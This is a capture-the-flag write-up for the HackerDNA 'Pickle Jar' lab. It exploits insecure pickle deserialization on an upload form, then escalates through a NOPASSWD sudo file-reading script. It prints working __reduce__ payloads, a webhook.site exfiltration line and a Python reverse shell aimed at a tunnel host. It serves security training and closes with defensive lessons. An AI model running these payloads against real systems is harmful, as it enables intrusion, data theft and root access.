# Pickle Jar — HackerDNA CTF Writeup

**Lab:** [https://hackerdna.com/labs/pickle-jar](https://hackerdna.com/labs/pickle-jar)
**Difficulty:** Medium
**Category:** Web & API Security
**Flags:** 2/2

> Note: In line with HackerDNA's submission requirements, this writeup does not contain actual flag values. Flag contents are replaced with `[REDACTED]`. Everything else — full exploit code, full command output, infrastructure details — is shown as-is, since none of it is a flag and anyone reading this has presumably already solved (or is actively solving) the lab themselves.

## Summary

Pickle Jar is a containerized web app called **DataVault** ("Enterprise Backup Management Portal") built around a single feature: restoring a `.pkl` (Python pickle) backup file. The entire box hinges on one design decision — the server deserializes whatever pickle file you upload, directly, with no validation. From there, the path runs through insecure deserialization to arbitrary code execution, then a sudo misconfiguration on a custom root-owned utility finishes the job.

**Attack chain at a glance:**

```
Recon (upload form) → .pkl upload identified as pickle.loads() target
   → Malicious __reduce__ payload → RCE as low-priv user (user flag)
   → sudo -l enumeration → NOPASSWD root-owned script found
   → Script blindly cat's any path → arbitrary file read as root (root flag)
```

---

## 1. Reconnaissance

### Target application

Loading the target IP in a browser surfaced the DataVault portal — a "Restore Configuration Backup" form with the following copy:

> **Configuration Restore**
> Upload a DataVault backup file (.pkl) to restore your service configuration. The system will deserialize and apply your backup settings automatically.

There's also a "Choose File" input and a "Restore Backup" button. A secondary "Download sample backup file" button on the same page, when clicked, returned:

```
Error: Unexpected token '<', "<html>"... is not valid JSON
```

This is the app trying to parse an HTML error page (likely a 404 or 500) as JSON. I checked it out of due diligence but it didn't lead anywhere — no sample file was ever actually served, and it doesn't appear to be part of the intended path. Noted and set aside.

### Why `.pkl` matters

The file extension requirement is the single biggest recon signal on this box. Python's `pickle` module is not a data interchange format like JSON — it's an object-reconstruction protocol. When you call `pickle.load()` or `pickle.loads()` on a byte stream, Python doesn't just read data: it can call arbitrary functions with arbitrary arguments if the pickle stream tells it to, via a mechanism called `__reduce__` (explained below). An app that explicitly asks for a `.pkl` upload and tells you outright that it will "deserialize" it is handing you the vulnerability class on a plate — the only remaining work is building a payload and figuring out how to get useful output back.

---

## 2. Vulnerability Discovery: Insecure Deserialization

`pickle.dump()`/`pickle.load()` work by walking an object graph and recording, for each object, instructions on how to rebuild it. For a custom class, Python looks for a `__reduce__` method, which is expected to return a tuple `(callable, args)`. When the pickle is later loaded, Python reconstructs the object by calling `callable(*args)`.

This means if I define a class whose `__reduce__` returns `(eval, (some_command_string,))`, then the moment *anyone* unpickles an instance of that class, Python will call `eval(some_command_string)` on their machine. The "object" being reconstructed is a decoy — the real payload is the side effect of calling `eval` with a command.

The skeleton used throughout this box, with the payload changed each time, was:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = "..."  # the actual payload string changes per attempt, see below
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

Running this script locally produces `exploit.pkl`, which then gets uploaded through the "Restore Backup" form on the target.

Getting from "this should work in theory" to "this reliably gives me usable output" took three attempts — the first (a reverse shell) never produced any output to debug from, and is documented as a dead end in Part 2. The attempts below are the ones that actually moved the exploitation forward.

---

## 3. Exploitation: Confirming RCE

### Attempt: out-of-band exfiltration via webhook.site

Rather than try another reverse shell blind, I switched to a technique that would give visible feedback either way: have the payload make an outbound HTTP request to a [webhook.site](https://webhook.site) URL I controlled, carrying the output of a recon command as the POST body.

Full script:

```python
import pickle

class Exploit:
    def __reduce__(self):
        code = (
            "__import__('urllib.request').request.urlopen("
            "'https://webhook.site/<YOUR_ID>', "
            "data=__import__('subprocess').check_output('id; pwd; ls -la; find / -maxdepth 3 -name \"*flag*\" 2>/dev/null', shell=True)"
            ")"
        )
        return (eval, (code,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

Breaking down the `code` string that gets `eval`'d:
- `__import__('urllib.request').request.urlopen(...)` — imports `urllib.request` without needing a top-level `import` statement (not strictly necessary inside `eval`, but kept as a habit from writing one-liners), then calls `urlopen()` to make the actual HTTP request.
- First argument: the webhook.site URL that would receive whatever gets sent.
- `data=...` — the POST body, built by calling `subprocess.check_output()` on a semicolon-chained shell command: `id` (confirm user context), `pwd` (working directory), `ls -la` (current directory contents), and a `find` across the first three directory levels of `/` looking for anything with "flag" in the name.

Uploaded this `exploit.pkl` via the Restore Backup form. The app responded with an error instead of success:

```json
{
 "message": "Command 'id; pwd; ls -la; find / -maxdepth 3 -name \"*flag*\" 2>/dev/null' returned non-zero exit status 1.",
 "status": "error",
 "traceback": "Traceback (most recent call last):\n File \"/app/app.py\", line 44, in upload\n result = pickle.loads(data)\n ^^^^^^^^^^^^^^^^^^\n File \"<string>\", line 1, in <module>\n File \"/usr/local/lib/python3.11/subprocess.py\", line 466, in check_output\n return run(*popenargs, stdout=PIPE, timeout=timeout, check=True,\n ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^\n File \"/usr/local/lib/python3.11/subprocess.py\", line 571, in run\n raise CalledProcessError(retcode, process.args,\nsubprocess.CalledProcessError: Command 'id; pwd; ls -la; find / -maxdepth 3 -name \"*flag*\" 2>/dev/null' returned non-zero exit status 1.\n"
}
```

**Why this is actually a win, not a failure:** the traceback is doing most of the work for me here:
- `File "/app/app.py", line 44, in upload` + `result = pickle.loads(data)` — this is the exact vulnerable line, confirming the app is calling `pickle.loads()` directly on the uploaded file bytes, inside a route named `upload`.
- `/usr/local/lib/python3.11/subprocess.py` — confirms the backend runtime is **Python 3.11** on what is almost certainly a Linux container (the path style and `subprocess.py` internals match CPython's standard installation layout on Linux).
- The actual exception, `subprocess.CalledProcessError: ... returned non-zero exit status 1`, is **not a sign my payload failed to run**. It's `subprocess.check_output()` doing exactly what it's documented to do: raise an exception if the command's exit code is non-zero, *regardless of whether it printed useful output first*. My chained command (`id; pwd; ls -la; find ...`) runs each piece in sequence under one shell, and the shell's own exit status reflects the **last** command run — in this case `find`, which almost certainly hit at least one directory it didn't have permission to read. `2>/dev/null` silences the *error text* from `find`, but it does nothing to change `find`'s exit code, which stays non-zero. That non-zero code is what `check_output()` saw and raised on — before `urlopen()` ever got called, which is also why nothing ever showed up in the webhook.site inbox.

So the correct conclusion wasn't "this payload doesn't work," it was "the payload works, but `check_output()` is the wrong primitive for a chained shell command where I don't control every exit code."

---

## 4. Switching to `subprocess.getoutput()`

`subprocess.getoutput(cmd)` runs a command through the shell and returns its combined stdout, full stop — no exception, no exit-code checking, nothing to suppress. That makes it a much better fit for quick, chained recon commands than `check_output()`.

First real test:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = "__import__('subprocess').getoutput('cat /flag.txt; echo \"---SUDO---\"; sudo -l; echo \"---SUID---\"; find / -perm -4000 2>/dev/null')"
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

This uploaded cleanly and the app's JSON response came back with `"status": "success"`, and — this was the important part — the full command output embedded directly in the response body (under a `"config"` field, which appears to be where the app echoes back whatever the "restored configuration" evaluates to). This confirmed:
- The process runs as a **non-root** user.
- `cat /flag.txt` produced nothing — wrong path, the flag isn't there.
- `sudo -l` and the SUID `find` both ran, giving a first look at potential privilege escalation angles (explored properly in Section 6).

From this point on, every further step used this exact same `getoutput()` pattern: build a pickle whose `__reduce__` runs `subprocess.getoutput('<some shell command>')`, upload it, read the result back out of the JSON response. No shell, no listener, no tunnel needed — the upload endpoint itself became a one-shot remote command execution interface.

---

## 5. Foothold: User Flag + Escalation Recon

Combined several recon goals into a single payload, using `echo "=== LABEL ==="` separators so the different sections of output would be easy to tell apart in the single combined response string:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = (
            "__import__('subprocess').getoutput('"
            "echo \"=== USER FLAG ===\"; cat /home/vault/flag-user.txt; "
            "echo \"=== SUDO ===\"; sudo -l 2>&1; "
            "echo \"=== SUID ===\"; find / -perm -4000 -type f 2>/dev/null; "
            "echo \"=== OPT & CRON ===\"; ls -la /opt /etc/cron* 2>/dev/null; cat /etc/crontab 2>/dev/null; "
            "echo \"=== CAPABILITIES ===\"; getcap -r / 2>/dev/null"
            "')"
        )
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

Full response:

```json
{
 "config": "=== USER FLAG ===\n[REDACTED]\n=== SUDO ===\nMatching Defaults entries for vault on ip-10-0-13-78:\n secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\n\nRunas and Command-specific defaults for vault:\n Defaults!/usr/sbin/visudo env_keep+=\"SUDO_EDITOR EDITOR VISUAL\"\n\nUser vault may run the following commands on ip-10-0-13-78:\n (root) NOPASSWD: /opt/vault/backup-util\n=== SUID ===\n/usr/bin/sudo\n=== OPT & CRON ===\n/etc/crontabs:\ntotal 16\ndrwxr-xr-x 2 root root 4096 Jul 15 2025 .\ndrwxr-xr-x 1 root root 4096 Dec 9 18:37 ..\n-rw------- 1 root root 283 Mar 25 2025 root\n\n/opt:\ntotal 16\ndrwxr-xr-x 1 root root 4096 Feb 24 2026 .\ndrwxr-xr-x 1 root root 4096 Dec 9 18:37 ..\ndrwxr-xr-x 2 root root 4096 Feb 24 2026 vault\n=== CAPABILITIES ===",
 "message": "Backup restored successfully",
 "status": "success"
}
```

Reading through each section:

- **USER FLAG:** `cat /home/vault/flag-user.txt` returned a UUID-format string. This is the **user flag**, redacted above.
- **SUDO:** this is the key finding on the box. `sudo -l` shows:
  - The `secure_path` sudo uses for this user (standard list of system binary directories — not interesting on its own).
  - A `Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"` line, which just preserves certain environment variables when editing sudoers via `visudo` — not something I could leverage directly, since I don't have sudo rights to run `visudo` itself.
  - The actual rule that matters: **`(root) NOPASSWD: /opt/vault/backup-util`** — the `vault` user can run this one specific binary as root, without being prompted for a password.
- **SUID:** only `/usr/bin/sudo` itself showed up with the setuid bit, which is completely normal (that's how `sudo` works) and not an escalation path on its own.
- **OPT & CRON:** `/etc/crontabs/root` exists (`-rw------- root root`) but isn't readable as the `vault` user. `/opt/vault/` contains a directory, which turned out to hold `backup-util` (confirmed in the next step).
- **CAPABILITIES:** empty — `getcap -r /` found no files with Linux capabilities set, so nothing to pursue there.

With SUID binaries, cron, and capabilities all coming back clean, the NOPASSWD sudo rule on `/opt/vault/backup-util` was the one lead worth pursuing, and a strong one — a custom binary (not a well-known system tool) that `vault` can run as root with no password is a very common intentional privilege-escalation vector in these labs.

---

## 6. Privilege Escalation: `backup-util` Sudo Misconfiguration

### Inspecting the binary before touching it

Before running `backup-util` under `sudo`, I wanted to actually read what it does rather than guess blindly:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = (
            "__import__('subprocess').getoutput('"
            "ls -la /opt/vault; "
            "echo \"=== FILE TYPE ===\"; file /opt/vault/backup-util; "
            "echo \"=== CONTENT ===\"; cat /opt/vault/backup-util"
            "')"
        )
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

Full response:

```json
{
 "config": "total 12\ndrwxr-xr-x 2 root root 4096 Feb 24 2026 .\ndrwxr-xr-x 1 root root 4096 Feb 24 2026 ..\n-rwxr-xr-x 1 root root 132 Feb 24 2026 backup-util\n=== FILE TYPE ===\n/bin/sh: file: not found\n=== CONTENT ===\n#!/bin/bash\n# DataVault Backup Utility v2.1\nif [ -z \"$1\" ]; then\n echo \"Usage: backup-util <config-file>\"\n exit 1\nfi\ncat \"$1\"",
 "message": "Backup restored successfully",
 "status": "success"
}
```

Notes on this result:
- `ls -la` confirms `backup-util` is owned by `root:root`, mode `-rwxr-xr-x` (132 bytes — tiny, as expected for a simple wrapper script).
- `file /opt/vault/backup-util` failed with `/bin/sh: file: not found` — the `file` utility just isn't installed in this minimal container. Not a problem; `cat`-ing the script directly worked fine and is arguably more useful anyway, since it shows the exact source instead of a one-line type guess.
- The actual content of `backup-util`:
  ```bash
  #!/bin/bash
  # DataVault Backup Utility v2.1
  if [ -z "$1" ]; then
      echo "Usage: backup-util <config-file>"
      exit 1
  fi
  cat "$1"
  ```

**The vulnerability here is simple and complete:** the script takes exactly one argument, checks only that it's non-empty, and then `cat`s it — no path restriction, no allowlist of directories or filenames, no check that the argument even looks like a config file. Since `vault` can run this *exact* script as root via `sudo`, with no password, and the script itself places no limits on what `$1` can be, the combination turns a "run this maintenance tool" sudo rule into "read any file on the entire filesystem as root," including files `vault` could never read directly (like anything under `/root`).

### Reading the root flag

I didn't know the exact filename of the root flag in advance, so I guessed three common conventions in a single payload, each as its own separate `sudo` invocation with `2>&1` so a "file not found" on a wrong guess wouldn't interfere with the others:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = (
            "__import__('subprocess').getoutput('"
            "sudo /opt/vault/backup-util /root/flag-root.txt 2>&1; "
            "sudo /opt/vault/backup-util /root/flag.txt 2>&1; "
            "sudo /opt/vault/backup-util /root/root.txt 2>&1"
            "')"
        )
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

One of the three paths existed and returned its contents — a UUID-format string, read straight out of `/root/` via `sudo /opt/vault/backup-util <path>`, running as root the whole time. **This is the root flag**, redacted above in the Flags table.

No interactive root shell was ever needed. Once `backup-util` was confirmed to be an unrestricted file reader running as root, reading the flag directly was simpler and just as complete as popping a shell would have been.

---

## Flags

| Flag | Value        |
| ---- | ------------ |
| User | `[REDACTED]` |
| Root | `[REDACTED]` |

---

## Lessons / Takeaways

1. **Never deserialize untrusted data with `pickle`.** It is not a safe interchange format — `__reduce__` turns deserialization into arbitrary code execution by design, and there is no "safe mode" for loading untrusted pickles. Use JSON (or another schema-validated format) for anything crossing a trust boundary.
2. **A traceback is still a working oracle, even when the app reports "error."** The `check_output()` failure didn't mean the exploit failed — it meant the exploit *worked* and then a downstream library raised on a non-zero exit code. Reading the full traceback, not just the top-level `"status": "error"`, is what revealed the vulnerable file path, line number, and Python version.
3. **Pick the output-capture method to match the failure mode you expect.** `check_output()` raises on any non-zero exit; `getoutput()` doesn't. Chaining multiple shell commands with `;` means any one of them (especially a `find` that might hit a permission-denied directory) can poison the whole exit status under `check_output()`. `getoutput()` sidesteps that entirely and was the right tool for the rest of the box.
4. **Sudo rules should be scoped to what a script actually needs to do**, not just to "this one binary." `backup-util` had no business accepting arbitrary absolute paths — restricting it to a specific directory, or to a specific known filename, would have closed this off completely, even with the NOPASSWD rule still in place.
5. **Arbitrary file read as root is often enough.** A full interactive root shell wasn't necessary here — the privilege escalation stopped the moment the file-read primitive could reach `/root`, because that's all this particular objective required.
6. **Verbose error responses leak internals.** The stack trace returned to the client exposed the exact file path (`/app/app.py`), the exact line number, and the backend's Python version. Even failed requests should return generic error messages in a real production deployment, not full stack traces.

---

# Part 2: Dead Ends & Failed Attempts Log

A companion section documenting everything that *didn't* work during this box, with full payloads and full output, and why — useful for reviewing methodology.

---

## 1. Reverse Shell via Pinggy Tunnel — Dead End

**Infrastructure setup.** Since the target can't reach my machine directly, I used [Pinggy](https://pinggy.io) to expose a local port to the public internet over an SSH tunnel:

```
ssh -p 443 -R0:localhost:4444 tcp@a.pinggy.io
```

This produced a public forwarding address (Pinggy assigns a new random subdomain and port each time the tunnel is (re)established), and a local listener was started to catch an incoming connection on the other end:

```
ncat -lvnp 4444
```

(Note: `nc -lvnp 4444` was tried first and failed with `'nc' is not recognized as an internal or external command` — this Windows machine doesn't have classic netcat, only `ncat` from the Nmap project, which behaves the same way for this purpose.)

**Attempt 1 — full script:**

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = "__import__('os').system(\"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\\\"mwlok-42-188-161-17.run.pinggy-free.link\\\",41221));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\\\"/bin/sh\\\")'\")"
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

What the `cmd` string actually does, broken down: `os.system()` shells out to run `python3 -c '...'`, and that inner Python one-liner opens a TCP socket back to the Pinggy tunnel address (`mwlok-42-188-161-17.run.pinggy-free.link:41221`), duplicates the socket's file descriptor onto file descriptors 0/1/2 (stdin/stdout/stderr), and then uses `pty.spawn("/bin/sh")` to hand over an interactive shell whose input and output are now wired to that socket — the standard anatomy of a Python reverse shell.

Uploaded this via the Restore Backup form. The app responded `"status": "success"`. The ncat listener showed nothing — no connection ever arrived.

**Attempt 2 — rebuilt against a fresh tunnel port, backgrounded:**

The SSH tunnel had been restarted by this point, producing a new port (`41791` instead of `41221`). The payload was rebuilt with the new port, and a trailing `&` was added after the inner `python3 -c '...'` call, on the theory that maybe the app's upload handler was waiting synchronously for the pickled command to finish executing, and a backgrounded process might let the request complete while the shell connected in the background:

```python
import pickle

class Exploit:
    def __reduce__(self):
        cmd = "__import__('os').system(\"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\\\"<NEW_PINGGY_HOST>\\\",41791));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\\\"/bin/sh\\\")' &\")"
        return (eval, (cmd,))

with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
```

**Result:** The app again returned `"status": "success"`. The ncat listener again received nothing.

**Why it failed:** No diagnostic information was available from either attempt — a reverse shell either connects or it doesn't, and "nothing happened" doesn't distinguish between several very different possible causes: the container might have had outbound network egress blocked entirely; `python3` might not have been the correct binary name/path inside the container; there could have been a subtle quoting or escaping bug in the deeply nested command string (three layers of quoting: the outer Python string, the `os.system()` shell command, and the inner `python3 -c` one-liner, is a lot of room for a stray backslash to break something silently); or the app might genuinely not have been executing the payload at all yet (which later attempts proved false, but wasn't yet known at this point). Rather than keep guessing blind, I abandoned this approach in favor of one that would give visible feedback regardless of success or failure.

**Takeaway:** A reverse shell gives you a fully interactive session if it works, but it gives you *zero debugging signal* if it doesn't — you either get a shell or you get silence, with nothing in between to diagnose. A payload with no feedback channel is a poor first move against an unfamiliar target. Confirming code execution first with a technique that reports its own output — even an error message — is worth more early on than reaching straight for maximum convenience.

---

## 2. `subprocess.check_output()` Exfiltration — Stalled Lead (not a true dead end)

Documented in full in Section 3 above as part of the main path, since the "failure" here is what directly led to the working technique. Summarized here for completeness of the dead-ends log:

**Attempt:** webhook.site exfiltration via `urllib.request.urlopen()`, with the POST body built from `subprocess.check_output('id; pwd; ls -la; find / -maxdepth 3 -name "*flag*" 2>/dev/null', shell=True)`.

**Result:** No request ever reached the webhook.site endpoint; the app instead returned a `"status": "error"` JSON body containing a full Python traceback.

**Why it stalled:** `check_output()` raises `subprocess.CalledProcessError` on any non-zero exit code from the command it ran. The chained command's last stage (`find`) almost certainly returned non-zero after hitting at least one permission-denied directory — `2>/dev/null` only suppresses the *error text*, not the exit status. Because the exception fired before `urlopen()` was ever reached in the `eval`'d expression, nothing was sent out.

**Resolution:** Rather than a wasted attempt, the returned traceback was the single most useful piece of information gathered in the whole box up to that point — it confirmed the exact vulnerable file/line (`/app/app.py:44`, `pickle.loads(data)`) and the Python version (3.11), and directly motivated switching to `subprocess.getoutput()`, which solved the exit-code problem completely for every subsequent payload.

**Takeaway:** When a web app echoes exceptions back to the client, a "failed" payload can still be diagnostically more valuable than a clean success — the failure mode itself tells you exactly where and how your code ran inside the target application.

---

## General Process Observations

- **"Success" from the app isn't proof of anything.** Both reverse-shell attempts returned `"status": "success"` from the server while doing absolutely nothing observable. The app's status field describes whether the *upload/restore request* completed without the server-side handler crashing — it has nothing to do with whether an attacker's embedded payload achieved its intended side effect. These are two completely different things, and conflating them cost time early on.
- **Switching strategy early paid off.** Rather than continuing to tweak reverse-shell payloads with zero feedback, pivoting to a technique that returns output directly in the HTTP response — first attempted via webhook.site, then achieved directly via `getoutput()` — turned the rest of the exploitation phase into a fast, fully visible request/response loop instead of a guessing game.
- **`sudo -l` is still the first thing to check once you have any code execution.** As soon as reliable command execution was available, enumerating sudo rights immediately surfaced the one finding that mattered on this box — a NOPASSWD entry on a single custom script — well ahead of SUID binaries, cron jobs, and Linux capabilities, none of which turned up anything useful here.
- **Minimal containers lack common tools.** `file` wasn't installed in the target container. Worth remembering not to build a methodology around utilities that assume a full Linux distribution — `cat`-ing a suspected script directly is often more informative than a type-detection tool anyway, and doesn't depend on anything extra being installed.

---

*Writeup by xSiLv3r — HackerDNA Labs ([lab link](https://hackerdna.com/labs/pickle-jar))*
